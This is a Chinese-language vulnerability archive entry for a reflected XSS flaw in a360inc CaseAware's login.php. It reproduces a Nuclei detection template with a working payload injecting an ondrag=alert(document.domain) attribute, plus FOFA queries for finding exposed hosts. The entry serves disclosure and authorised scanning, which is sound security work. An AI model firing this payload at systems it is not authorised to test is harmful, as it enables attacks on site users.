---
title: 'caseaware-xss: CaseAware a360inc - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: a360inc
product: XSS
published: '2026-08-18'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/caseaware-xss.yaml
biupoc_url: https://poc.biu.life/ti/qsFuql6ekTWi9Q0pPxktn6S3_-mdBDCMZLqtHMiwQIYarTb3Tft4Zi1JVFVHN75pezu14oGDOWwLzsZMO_cdz7voav9J9WG6rzO_
references:
- https://s4e.io/tools/caseaware-cross-site-scripting-cve-2024-25669
- https://pentest-tools.com/vulnerabilities-exploits/caseaware-a360inc-cross-site-scripting_22511
- https://www.exploit-db.com/exploits/42042
- https://nvd.nist.gov/vuln/detail/CVE-2017-5631
- https://vulmon.com/exploitdetails?qidtp=exploitdb&qid=12f102b02a067a6f0b583a0597895a4c
- https://raw.githubusercontent.com/projectdiscovery/nuclei-templates/main/http/cves/2017/CVE-2017-5631.yaml
- https://www.cnvd.org.cn/flaw/show/CNVD-2017-07009
- https://www.uedbox.com/exploits/78779/
- https://www.nmmapper.com/st/exploitdetails/42042/38969/kmcis-caseaware-cross-site-scripting
- https://www.openbugbounty.org/incidents/228262/
---

# caseaware-xss: CaseAware a360inc - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/qsFuql6ekTWi9Q0pPxktn6S3_-mdBDCMZLqtHMiwQIYarTb3Tft4Zi1JVFVHN75pezu14oGDOWwLzsZMO_cdz7voav9J9WG6rzO_) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：XSS
- **收录日期**：2026-08-18
- **PoC 状态**：Public

## 描述

a360inc CaseAware contains a reflected cross-site scripting vulnerability via the user parameter transmitted in the login.php query string. This is a bypass of the fix reported in 2017

## PoC

```yaml
id: caseaware-xss

info:
  name: CaseAware a360inc - Cross-Site Scripting
  author: r3naissance
  severity: medium
  description: |
    a360inc CaseAware contains a reflected cross-site scripting vulnerability via the user parameter transmitted in the login.php query string. This is a bypass of the fix reported in 2017
  impact: |
    Successful exploitation of this vulnerability could allow an attacker to inject malicious scripts into web pages viewed by users, leading to potential data theft, session hijacking, or defacement
  remediation: |
    To remediate this vulnerability, it is recommended to apply the latest patches or updates provided by the vendor.
  reference:
    - https://nvd.nist.gov/vuln/detail/CVE-2024-25669
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 6.1
    cwe-id: CWE-79
    epss-score: 0.00286
    epss-percentile: 0.65504
    cpe: cpe:2.3:a:a360inc:caseaware:-:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    vendor: a360inc
    product: caseaware
    fofa-query:
      - title="CaseAware"
      - title="caseaware"
  tags: xss,caseaware,a360inc,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/login.php?mid=0&usr=test%27%20draggable=true%20ondrag=alert(document.domain)%20value=%27p"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "value='test' draggable=true ondrag=alert(document.domain)"
          - "CaseAware"
        condition: and

      - type: word
        part: header
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 4a0a0047304502210086f01f3117005b81a35381f54efa2a59b2d162ee1868bdb201f316fa1cf93e4602202d8f5028fbbbc26ab87990b0c81b51fe9535eac2b5f3c158588c9520ca71d449:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_caseaware-xss-caseaware-a360inc-cross-site-scripting.yaml`](../../pocs/2026/2026_caseaware-xss-caseaware-a360inc-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/caseaware-xss.yaml
- https://s4e.io/tools/caseaware-cross-site-scripting-cve-2024-25669
- https://pentest-tools.com/vulnerabilities-exploits/caseaware-a360inc-cross-site-scripting_22511
- https://www.exploit-db.com/exploits/42042
- https://nvd.nist.gov/vuln/detail/CVE-2017-5631
- https://vulmon.com/exploitdetails?qidtp=exploitdb&qid=12f102b02a067a6f0b583a0597895a4c
- https://raw.githubusercontent.com/projectdiscovery/nuclei-templates/main/http/cves/2017/CVE-2017-5631.yaml
- https://www.cnvd.org.cn/flaw/show/CNVD-2017-07009
- https://www.uedbox.com/exploits/78779/
- https://www.nmmapper.com/st/exploitdetails/42042/38969/kmcis-caseaware-cross-site-scripting
- https://www.openbugbounty.org/incidents/228262/
